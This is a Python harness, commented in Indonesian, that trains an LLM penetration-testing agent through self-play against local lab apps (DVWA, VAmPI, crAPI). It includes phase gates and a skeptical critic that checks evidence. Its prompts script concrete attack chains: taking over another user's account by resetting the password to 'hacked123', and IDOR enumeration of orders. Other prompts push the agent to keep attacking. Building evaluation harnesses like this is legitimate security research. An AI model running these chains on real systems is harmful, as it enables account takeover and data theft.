# Gate: sebelum RECON cukup (min 1 get_headers/get_body_summary), tool EXPLOIT di-REFUSE + diarahin recon.
# Setelah recon -> bebas. Opt-in env TASK_GRAPH (default on). Nggak nyentuh verdict-gate/critic/FP.
_TASK_GRAPH_ON = os.environ.get("TASK_GRAPH", "1") not in ("0", "", "no", "off")
_RECON_TOOLS = ("get_headers", "get_body_summary")
# tool yg butuh konteks recon dulu (nembak target spesifik). run_code DIKECUALIKAN (seeder live-asing
# sudah recon sendiri di dalam kodenya) spy mode live-asing nggak ketahan.
_EXPLOIT_NEEDS_RECON = ("test_param", "test_login", "test_cmd_inject", "test_idor",
                        "test_mass_assignment", "test_cookie_jwt", "test_graphql", "fuzz")

def _did_recon(history):
    for h in history:
        if h.get("tool") in _RECON_TOOLS and "ERROR" not in str(h.get("result", ""))[:12]:
            return True
    return False

def _task_graph_refuse(tname, history, step):
    """Return pesan REFUSE kalau fase dilanggar, else None. MAKSA recon sebelum exploit spesifik."""
    if not _TASK_GRAPH_ON:
        return None
    if tname in _EXPLOIT_NEEDS_RECON and not _did_recon(history) and step <= 3:
        return ("REFUSED [TASK-GRAPH]: recon FIRST. Before attacking a specific parameter you must "
                "understand the target. Call get_body_summary (to read real input_names + links) OR "
                "get_headers now, THEN pick your exploit based on what actually exists. "
                "Attacking a guessed parameter wastes a step.")
    return None

# --- #3 TASK-GRAPH PENUH: state-machine berfase (Incalmo/VulnBot-PTG). Nuntun arah per fase. ---
def _task_phase(history):
    """Tentukan fase sekarang dari history: RECON -> MAP -> EXPLOIT -> VERDICT."""
    if not _TASK_GRAPH_ON:
        return None
    did_recon = _did_recon(history)
    got_params = any(("input_names" in str(h.get("result","")) or "PARAM_FOUND=" in str(h.get("result",""))) for h in (history or []))
    did_exploit = any(h.get("tool") in ("run_code",)+_EXPLOIT_NEEDS_RECON for h in (history or []))
    has_flag = _history_has_flag(history)
    if has_flag:
        return "VERDICT"
    if not did_recon:
        return "RECON"
    if did_recon and not (got_params or did_exploit):
        return "MAP"
    return "EXPLOIT"

def _phase_prompt(history):
    """Inject status fase + aksi yg DIHARAPKAN per fase (nuntun 7B, lengkapi gate keras)."""
    ph = _task_phase(history)
    if not ph:
        return ""
    guide = {
      "RECON":   "[PHASE RECON] Step 1: understand the target. Call get_body_summary (real input_names+links) and/or get_headers. Do NOT attack yet.",
      "MAP":     "[PHASE MAP] You have recon. Now identify: which params exist? which tech/vuln-class fits? Pick ONE concrete param+class, then exploit it. If params look few, run the Arjun discovery block first.",
      "EXPLOIT": "[PHASE EXPLOIT] You know the params. Run a REAL exploit via run_code (use the seeder/arsenal blocks AS-IS) or a test_* tool. Chase a concrete artefact.",
      "VERDICT": "[PHASE VERDICT] You have a confirmed flag. CONCLUDE now: verdict=vulnerable, quote the exact artefact line.",
    }
    return "\n\n" + guide.get(ph, "")
# ================================================================================================

# ======================= CRITIC-PASS (ide riset #1: GPTLens/XBOW validators) =======================
# LLM pass KEDUA berperan SKEPTIS: tugasnya CUMA menolak artefak yang bukan bukti nyata.
# Cuma bisa MENURUNKAN verdict (vulnerable->not_confirmed), NGGAK PERNAH menaikkan -> mustahil nambah FP.
# Dipakai HANYA utk flag berbasis-stdout (lebih mungkin ambigu); flag preset deterministik di-skip (udah
# diverifikasi harness ketat). Error/timeout -> ACCEPT (jangan bikin false-negative gara2 critic mati).
_CRITIC_ON = os.environ.get("CRITIC_PASS", "1") not in ("0", "", "no", "off")
# flag yang LAYAK dikritik = yang nilainya dari TEKS stdout run_code (bisa ketipu teks nyasar):
# RISET #9: critic JANGAN override bukti eksekusi yg udah diverifikasi harness regex.
# custom_exploit_confirmed SELALU dari _custom_exploit_evidence (regex deterministik: uid=/creds/
# ROWS/sql_dump/marker seeder) -> itu bukti PASTI, bukan penilaian-teks -> KELUARIN dari critic
# (dulu bikin false-negative: ROWS creds DVWA di-REJECT critic 7B). Critic cuma utk flag ambigu
# non-deterministik (info_leak/anomaly) yg nggak punya verifikasi regex ketat.
_CRITIC_FLAGS = ("info_leak_confirmed", "anomaly_confirmed")

# marker seeder DETERMINISTIK (regex unik, diverifikasi harness) -> SKIP critic, udah pasti bukti.
_DETERMINISTIC_MARKERS = ("XSS_REFLECTED_RAW param=", "SQLI_ERROR param=", "SQLI_BOOLEAN param=",
                          "SQLI_TIME_BLIND param=", "NOSQLI_BOOLEAN param=", "PATH_TRAVERSAL param=",
                          "GRAPHQL_INTROSPECTION_OPEN ep=", "JWT_ALG_NONE_ACCEPTED", "PROTO_POLLUTION_REFLECTED param=",
                          "MASS_ASSIGNMENT_CONFIRMED", "GRAPHQL_INTROSPECTION_OPEN", "SSTI_CONFIRMED")
def _critic_evidence_line(history):
    """Ambil potongan stdout yang MEMBUAT salah satu _CRITIC_FLAGS true. None kalau nggak ada / marker deterministik (skip critic)."""
    for h in reversed(history):
        res = str(h.get("result", ""))
        hit = [f for f in _CRITIC_FLAGS if ('"%s": true' % f) in res or ('"%s":true' % f) in res]
        if hit and any(mk in res for mk in _DETERMINISTIC_MARKERS):
            return None, None   # marker seeder deterministik = bukti pasti, jgn dikritik
        if hit:
            # ambil blok STDOUT (bagian yg mengandung artefak), potong biar murah
            m = re.search(r"STDOUT:\n(.*?)(?:\nERROR:|\n\{\"custom_exploit_confirmed|$)", res, re.S)
            stdout = (m.group(1) if m else res)[:900]
            return hit[0], stdout
    return None, None

def _critic_verdict(target, vuln_class, flag, evidence):
    """True=ACCEPT (bukti nyata), False=REJECT (ambigu/palsu). Default ACCEPT saat ragu/error."""
    if not _CRITIC_ON:
        return True, "critic-off"
    sysmsg = ("You are a STRICT security evidence critic. Your ONLY job is to REJECT weak 'proof'. "
              "You are shown the raw stdout a scanner claims proves a real, exploited vulnerability. "
              "ACCEPT only if the stdout contains a CONCRETE artefact that could not appear by chance: "
              "real OS command output (uid=33(www-data)), a valid JWT, 2+ leaked credential values, "
              "/etc/passwd contents, cross-user data, or a reflected-unescaped payload echoed back. "
              "REJECT if it is just the word 'vulnerable'/'success', an HTTP status, a generic 500 error, "
              "a reflection that is actually HTML-escaped, or any text that merely RESEMBLES an artefact. "
              "When unsure, lean ACCEPT only if a concrete value is literally present; otherwise REJECT. "
              "Answer with EXACTLY one word: ACCEPT or REJECT, then a short reason.")
    usermsg = ("Target: %s\nClaimed vuln_class: %s\nClaimed flag: %s\n\nRaw stdout:\n%s\n\nVerdict (ACCEPT/REJECT + reason):" %
               (target, vuln_class or "?", flag, evidence or ""))
    try:
        ans = vllm_chat([{"role": "system", "content": sysmsg},
                         {"role": "user", "content": usermsg}], max_tokens=60, temperature=0.0)
    except Exception as e:
        return True, "critic-error:%s" % e      # critic mati -> jangan bikin false-negative
    a = (ans or "").strip().upper()
    if a.startswith("REJECT") or (" REJECT" in a[:40] and "ACCEPT" not in a[:40]):
        return False, (ans or "")[:200]
    return True, (ans or "")[:120]

def _apply_critic(target, obj, history):
    """Kalau verdict vulnerable + flag critic-relevant + critic REJECT -> turunin ke not_confirmed.
    Mengubah obj IN-PLACE. Return True kalau di-reject (buat logging/trace)."""
    if obj.get("verdict") != "vulnerable":
        return False
    flag, ev = _critic_evidence_line(history)
    if not flag:
        return False   # verdict pakai flag deterministik (preset) -> skip, harness udah verifikasi
    ok, reason = _critic_verdict(target, obj.get("vuln_class"), flag, ev)
    if not ok:
        obj["verdict"] = "not_confirmed"
        obj["_critic_rejected"] = True
        obj["_critic_reason"] = reason
        return True
    obj["_critic_accepted"] = reason[:80]
    return False
# ================================================================================================

def run_episode(target, ep_id):
    messages = [{"role": "system", "content": SYSTEM},
                {"role": "user", "content": "Authorized lab target URL: %s\nBegin. One JSON object.%s" % (target, _start_hint(target))}]
    history = []; attempts = []; seen_calls = {}; forced = False; pushed = [0]; chain_nudged = [False]; chain_pushed = [False]
    _TOK.last = None  # reset token tiap episode
    import random as _rc
    _crapi_rn = _rc.randint(100000, 999999)
    crapi_email = "hx%d@test.com" % _crapi_rn
    crapi_number = "9" + str(_rc.randint(100000000, 999999999))

    def force_conclude(tag):
        messages.append({"role": "user", "content": "Stop. Based ONLY on the tool outputs above, respond now with EXACTLY {\"done\":true,\"verdict\":\"vulnerable|not_confirmed\",\"vuln_class\":...,\"evidence\":<exact tool output string you actually saw>,\"analysis\":...}. Do not invent results. If no tool output proves a bug, verdict is 'not_confirmed'."})
        try:
            r2 = vllm_chat(messages, max_tokens=600, temperature=0.0)
        except Exception as e:
            return
        fobj = extract_json(r2)
        if fobj:
            # force conclude harus bener-bener conclude: kalau model malah balik tool-call / verdict invalid,
            # paksa jadi not_confirmed (anti verdict kosong/MISSING).
            if fobj.get("verdict") not in ("vulnerable", "not_confirmed"):
                has_flag = _history_has_flag(history)
                fobj = {"thought": fobj.get("thought", ""), "done": True,
                        "verdict": "vulnerable" if has_flag else "not_confirmed",
                        "vuln_class": fobj.get("vuln_class", "") or ("" if not has_flag else "unknown"),
                        "evidence": fobj.get("evidence", ""), "analysis": fobj.get("analysis", ""),
                        "_coerced_forced": True}
            # verdict-gate juga saat force: vulnerable tanpa flag true -> paksa not_confirmed
            if fobj.get("verdict") == "vulnerable" and not _history_has_flag(history):
                fobj["verdict"] = "not_confirmed"
                fobj["_downgraded_no_flag"] = True
            _apply_critic(target, fobj, history)   # CRITIC-PASS (#1): nolak artefak ambigu
            history.append({"step": len(history) + 1, "model": fobj, "final": True, "forced": True})

    for step in range(1, MAX_STEPS + 1):
        try:
            raw = vllm_chat(messages, max_tokens=420, temperature=_SMOKE_TEMP)
        except Exception as e:
            history.append({"step": step, "error": str(e)}); break
        obj = extract_json(raw)
        if not obj:
            try:
                raw = vllm_chat(messages, max_tokens=600, temperature=0.0)
                obj = extract_json(raw)
            except Exception:
                pass
        if not obj:
            forced = True; force_conclude("parsefail"); break
        if obj.get("done"):
            # FIX GLITCH verdict kosong/invalid: normalisasi -> not_confirmed (sekali minta ulang)
            if obj.get("verdict") not in ("vulnerable", "not_confirmed"):
                if not obj.get("_fixverdict"):
                    obj["_fixverdict"] = True
                    messages.append({"role": "assistant", "content": json.dumps(obj)})
                    messages.append({"role": "user", "content":
                        "[GUARD] Your 'verdict' must be EXACTLY \"vulnerable\" or \"not_confirmed\" (a non-empty string). "
                        "Re-emit the SAME conclusion with a valid verdict. One JSON object."})
                    continue
                obj["verdict"] = "not_confirmed"  # fallback kalau masih ngaco
            # VERDICT-GATE anti-false-positive: vulnerable wajib didukung flag true di tool output
            if (obj.get("verdict") == "vulnerable") and not _history_has_flag(history) and not obj.get("_regated"):
                obj["_regated"] = True
                messages.append({"role": "assistant", "content": json.dumps(obj)})
                messages.append({"role": "user", "content":
                    "[GUARD] You said 'vulnerable' but NO tool output in this session contains a *_confirmed/sql_error_signature flag set to true. "
                    "An HTTP 200/500, a status code, or a reflection is NOT proof. Either run a test_* tool that returns a true flag now, "
                    "or conclude verdict=\"not_confirmed\". Respond with ONE JSON object."})
                continue
            # CHAIN PERSISTENCE: target chain (VAmPI user resource), belum ada flag, belum selesai chain -> dorong lanjut
            if (obj.get("verdict") == "not_confirmed" and not chain_pushed[0] and not _history_has_flag(history)
                    and ":5000" in str(target) and re.search(r"/users/v1/(name|admin)", str(target))
                    and step < MAX_STEPS - 2):
                chain_pushed[0] = True
                allres = " ".join(str(h.get("result", "")) for h in history)
                tokm = re.search(r"(eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{4,})", allres)
                vic = _victim_of(target)
                msgc = ("[CHAIN] Don't give up — finish the chain. You have a token (%s): now http PUT %s/users/v1/%s/password "
                        "headers={\"Authorization\":\"Bearer $TOKEN\"} json={\"password\":\"hacked123\"} actor=\"atk\" victim=\"%s\". Use /password (NOT /email)." % (tokm.group(1)[:20], VAMPI, vic, tokm.group(1), vic)) if tokm else (
                        "[CHAIN] Don't give up — do the chain: http POST %s/users/v1/register then /login to get a token, then http PUT %s/password json={\"password\":\"hacked123\"} with it. Use FULL urls." % (VAMPI, vic))
                messages.append({"role": "assistant", "content": json.dumps(obj)})
                messages.append({"role": "user", "content": msgc + " One JSON object."})
                continue
            # CHAIN PERSISTENCE crAPI (:8888): belum ada flag, belum selesai chain -> dorong signup->login->test_idor
            if (obj.get("verdict") == "not_confirmed" and not chain_pushed[0] and not _history_has_flag(history)
                    and ":8888" in str(target) and step < MAX_STEPS - 2):
                chain_pushed[0] = True
                allres = " ".join(str(h.get("result", "")) for h in history)
                tokm = re.search(r"(eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{4,})", allres)
                if tokm:
                    msgc = ("[CHAIN] You have a JWT (%s...). Don't give up — finish BOLA now: "
                            "test_idor url=\"http://localhost:8888/workshop/api/shop/orders/1\" id_values=[1,2,3,4,5] "
                            "token=\"%s\". If other users' emails leak -> broken_object_auth_confirmed." % (tokm.group(1)[:20], tokm.group(1)))
                else:
                    msgc = ("[CHAIN] Don't give up — do the crAPI chain now: "
                            "1) http POST http://localhost:8888/identity/api/auth/signup json={\"name\":\"Hunter X\",\"email\":\"%s\",\"number\":\"%s\",\"password\":\"Test1234!\"} "
                            "2) http POST http://localhost:8888/identity/api/auth/login json={\"email\":\"%s\",\"password\":\"Test1234!\"} to grab the token "
                            "3) test_idor on /workshop/api/shop/orders/1 id_values=[1,2,3,4,5] with that token." % (crapi_email, crapi_number, crapi_email))
                messages.append({"role": "assistant", "content": json.dumps(obj)})
                messages.append({"role": "user", "content": msgc + " One JSON object."})
                continue
            # belum coba vektor exploit tajam yang relevan -> dorong coba (anti nyerah dini).
            # Verdict-gate di atas tetap jaga FP: model TIDAK bisa klaim vulnerable tanpa flag true.
            # Putaran 13: dorong sampai 2x (model qc12 terlalu konservatif -> flag-true turun).
            if (obj.get("verdict") == "not_confirmed" and pushed[0] < 2
                    and not _history_has_flag(history)
                    and step < MAX_STEPS - 1):
                pushed[0] += 1
                messages.append({"role": "assistant", "content": json.dumps(obj)})
                messages.append({"role": "user", "content":
                    "[PUSH] Do not give up — most of these lab endpoints ARE vulnerable; you just have not hit the right payload yet. "
                    + _suggest_vector(target, history) +
                    " Run ONE more real test now with a sharper payload. Only conclude not_confirmed after you have genuinely tried the class-specific exploit. One JSON object."})
                continue
            _apply_critic(target, obj, history)   # CRITIC-PASS (#1): nolak artefak ambigu sebelum verdict final
            history.append({"step": step, "model": obj, "final": True}); break
        tname = obj.get("tool"); targs = obj.get("args", {}) or {}
        if not tname:
            # model lupa field "tool" / kasih null -> jgn crash, minta format bener
            messages.append({"role": "user", "content":
                "ERROR: your JSON has no \"tool\" field. Reply ONE JSON object like "
                "{\"tool\":\"get_headers\",\"args\":{...}} using a valid tool name, or conclude."})
            continue
        sig = tname + "|" + json.dumps(targs, sort_keys=True)
        seen_calls[sig] = seen_calls.get(sig, 0) + 1
        repeated = seen_calls[sig] >= 2
        # loop-guard lebih ketat: probe_path diulang banyak (beda path pun) -> dorong ganti tool
        probe_spam = tname == "probe_path" and sum(1 for k in seen_calls if k.startswith("probe_path|")) >= 2
        stuck = sum(1 for v in seen_calls.values() if v >= 2)
        if tname == "probe_path" and "base" not in targs: targs["base"] = target
        _tg_refuse = _task_graph_refuse(tname, history, step)
        if repeated:
            result = "REFUSED: identical call already made. Pick a DIFFERENT tool, param, or vuln class — or conclude now."
        elif _tg_refuse:
            result = _tg_refuse
        elif probe_spam:
            result = "REFUSED: too many path guesses. STOP probing paths. Use test_param/test_login on a real parameter, or conclude."
        elif tname in TOOLS:
            result = TOOLS[tname](targs)
        else:
            result = "ERROR: unknown tool '%s'" % tname
        history.append({"step": step, "model": obj, "tool": tname, "args": targs, "result": result[:1200]})
        attempts.append("%s(%s) -> %s" % (tname, json.dumps(targs)[:80], result[:80]))
        messages.append({"role": "assistant", "content": json.dumps(obj)})
        nudge = ""
        if _history_has_flag([{"result": result}]):
            _ff = next((f for f in _HARD_FLAGS if ('"%s": true' % f) in result or ('"%s":true' % f) in result), "a flag")
            nudge += ("\n\n[CONFIRMED] This tool output shows %s=true — that is HARD PROOF of a real vulnerability. "
                      "CONCLUDE NOW: respond with {\"done\":true,\"verdict\":\"vulnerable\",...} and quote this exact line as evidence. "
                      "Do NOT keep testing and do NOT downgrade to not_confirmed — a confirmed flag stays valid even if later tests return false." % _ff)
        if repeated: nudge += "\n\n[GUARD] That exact call was REFUSED (duplicate). Change approach completely or conclude."
        # NUDGE CHAIN (step-aware, persisten): tuntun alur register->login->attack sampai dapat broken_object_auth.
        # Pakai URL ABSOLUT lengkap biar model nggak nulis URL rusak (http:/localhost).
        if ":5000" in str(target) and re.search(r"/users/v1/(name|admin)", str(target)) and not _history_has_flag(history):
            allres = " ".join(str(h.get("result", "")) for h in history)
            tokm = re.search(r"(eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{4,})", allres)
            did_register = "register" in json.dumps([h.get("args") for h in history])
            vic = _victim_of(target)
            if tokm:
                # sudah punya token -> dorong PUT korban
                nudge += ("\n\n[CHAIN] You HAVE a token now. Final step: call http PUT %s/users/v1/%s/password "
                          "with args headers={\"Authorization\":\"Bearer $TOKEN\"}, json={\"password\":\"hacked123\"}, "
                          "actor=\"atk\", victim=\"%s\". Changing ANOTHER user's password (204) proves broken_object_auth_confirmed. Use /password (NOT /email). Use the FULL url exactly." % (VAMPI, vic, vic))
            elif did_register:
                nudge += ("\n\n[CHAIN] You registered. Now LOGIN to get the token: http POST %s/users/v1/login "
                          "json={\"username\":\"atk\",\"password\":\"Passw0rd!1\"}. Read auth_token, then http PUT %s/users/v1/%s/password json={\"password\":\"hacked123\"} with that token to attack %s." % (VAMPI, VAMPI, vic, vic))
            else:
                nudge += ("\n\n[CHAIN] Attacking another user needs a token first. Step 1: http POST %s/users/v1/register "
                          "json={\"username\":\"atk\",\"password\":\"Passw0rd!1\",\"email\":\"atk@t.local\"}. "
                          "Then login, then http PUT name1/password json={\"password\":\"hacked123\"} with that token. Use FULL urls like %s/users/v1/... (never /localhost)." % (VAMPI, VAMPI))
        # NUDGE CHAIN crAPI (:8888) step-aware: tuntun signup->login->test_idor(token) sampai dapat BOLA.
        if ":8888" in str(target) and not _history_has_flag(history):
            allres = " ".join(str(h.get("result", "")) for h in history)
            tokm = re.search(r"(eyJ[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{8,}\.[A-Za-z0-9_\-]{4,})", allres)
            argdump = json.dumps([h.get("args") for h in history])
            did_signup = "auth/signup" in argdump
            did_login = "auth/login" in argdump
            if tokm:
                nudge += ("\n\n[CHAIN] You HAVE a JWT now. Final step to prove BOLA: call test_idor with args "
                          "url=\"http://localhost:8888/workshop/api/shop/orders/1\", id_values=[1,2,3,4,5], "
                          "token=\"%s\". If other users' emails leak -> broken_object_auth_confirmed." % tokm.group(1))
            elif did_signup and not did_login:
                nudge += ("\n\n[CHAIN] You signed up as %s. Now LOGIN to get the JWT: http POST "
                          "http://localhost:8888/identity/api/auth/login json={\"email\":\"%s\",\"password\":\"Test1234!\"}. "
                          "Read 'token' from the result, then run test_idor on /workshop/api/shop/orders/1 with it." % (crapi_email, crapi_email))
            elif not did_signup:
                nudge += ("\n\n[CHAIN] This is a crAPI REST API — do the BOLA chain. Step 1: http POST "
                          "http://localhost:8888/identity/api/auth/signup json={\"name\":\"Hunter X\","
                          "\"email\":\"%s\",\"number\":\"%s\",\"password\":\"Test1234!\"}. "
                          "Then login (same email), grab the token, then test_idor orders/1 id_values=[1,2,3,4,5] with it. "
                          "Stop guessing paths / run_code." % (crapi_email, crapi_number))
        if stuck >= 3: nudge += "\n\n[GUARD] You are stuck repeating vectors. CONCLUDE NOW based on evidence so far."
        try:
            nudge += _phase_prompt(history)   # #3 TASK-GRAPH PENUH: nuntun fase recon->map->exploit->verdict
        except Exception:
            pass
        nudge += _exploit_seeder(target, history)   # SEEDER exploit canggih (cmdi dulu)
        if _EXP is not None:
            try:
                nudge += _EXP.experience_prompt(target, history, _history_has_flag)
            except Exception:
                pass
            try:
                nudge += _EXP.seeder_live(target, history, _history_has_flag)  # seeder web-live generik (target asing)
            except Exception:
                pass
        if "ERROR: unknown tool" in result: nudge += "\n\n[GUARD] That tool does not exist. Use ONLY: get_headers, get_body_summary, probe_path, test_param, test_login, test_cookie_jwt, test_idor, test_mass_assignment, test_cmd_inject, test_graphql, http, fuzz, run_code."
        if step >= MAX_STEPS - 1: nudge += "\n\n[GUARD] Almost out of steps. CONCLUDE NOW."
        elif len(attempts) >= 3: nudge += "\n\n[attempts:\n" + "\n".join("- " + a for a in attempts[-5:]) + "\nSwitch vuln class, try run_code, or conclude.]"
        messages.append({"role": "user", "content": "TOOL RESULT:\n%s%s\n\nNext JSON object." % (result[:1500], nudge)})
    else:
        forced = True; force_conclude("exhaust")
    if _EXP is not None:
        try:
            _EXP.harvest_from_history(target, history, _custom_exploit_evidence, _history_has_flag)
        except Exception:
            pass
        try:
            _EXP.harvest_presets(target, history)  # AUTO-PANEN resep preset kebukti (AI keliling lab = bank keisi sendiri)
        except Exception:
            pass
    is_chain, chain_ev = _detect_chain(history)
    distinct_flags = sorted(set(f for h in history for f in _flags_in(str(h.get("result", "")))))
    return {"episode": ep_id, "target": target, "steps": len(history), "forced_conclusion": forced,
            "chain_confirmed": is_chain, "chain_evidence": chain_ev,
            "distinct_flags": distinct_flags, "multi_bug": len(distinct_flags) >= 2,
            "transcript": history}

def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--out", required=True)
    ap.add_argument("--episodes", type=int, default=300)
    ap.add_argument("--concurrency", type=int, default=32, help="episode paralel (isi GPU via vLLM batching)")
    args = ap.parse_args()

    # wait vLLM ready
    import time
    for _ in range(60):
        try:
            SESSION.get("http://127.0.0.1:8000/v1/models", timeout=5).raise_for_status()
            break
        except Exception:
            time.sleep(5)
    print("[selfplay-vllm] vLLM ready. episodes=%d concurrency=%d" % (args.episodes, args.concurrency), flush=True)
    try:
        _dvwa_login()
        _vampi_init()
        print("[selfplay-vllm] DVWA ready=%s VAmPI ready=%s" % (_DVWA_READY[0], _VAMPI_READY[0]), flush=True)
    except Exception as e:
        print("[selfplay-vllm] lab setup warn: %s" % e, flush=True)

    lock = threading.Lock()
    n_done = [0]; n_vuln = [0]
    f = open(args.out, "w", encoding="utf-8")
    def work(ep):
        target = WEIGHTED_TARGETS[(ep - 1) % len(WEIGHTED_TARGETS)]
        try:
            rec = run_episode(target, ep)
        except Exception as e:
            rec = {"episode": ep, "target": target, "error": str(e)}
        fin = next((h["model"] for h in rec.get("transcript", []) if h.get("final")), None)
        with lock:
            f.write(json.dumps(rec, ensure_ascii=False) + "\n"); f.flush()
            if fin: n_done[0] += 1
            if (fin or {}).get("verdict") == "vulnerable": n_vuln[0] += 1
            if n_done[0] % 20 == 0:
                print("  done=%d/%d vulnerable=%d" % (n_done[0], args.episodes, n_vuln[0]), flush=True)
        return ep

    with ThreadPoolExecutor(max_workers=args.concurrency) as ex:
        futs = [ex.submit(work, ep) for ep in range(1, args.episodes + 1)]
        for _ in as_completed(futs):
            pass
    f.close()
    print("[selfplay-vllm] DONE. concluded=%d vulnerable=%d -> %s" % (n_done[0], n_vuln[0], args.out), flush=True)

if __name__ == "__main__":
    main()
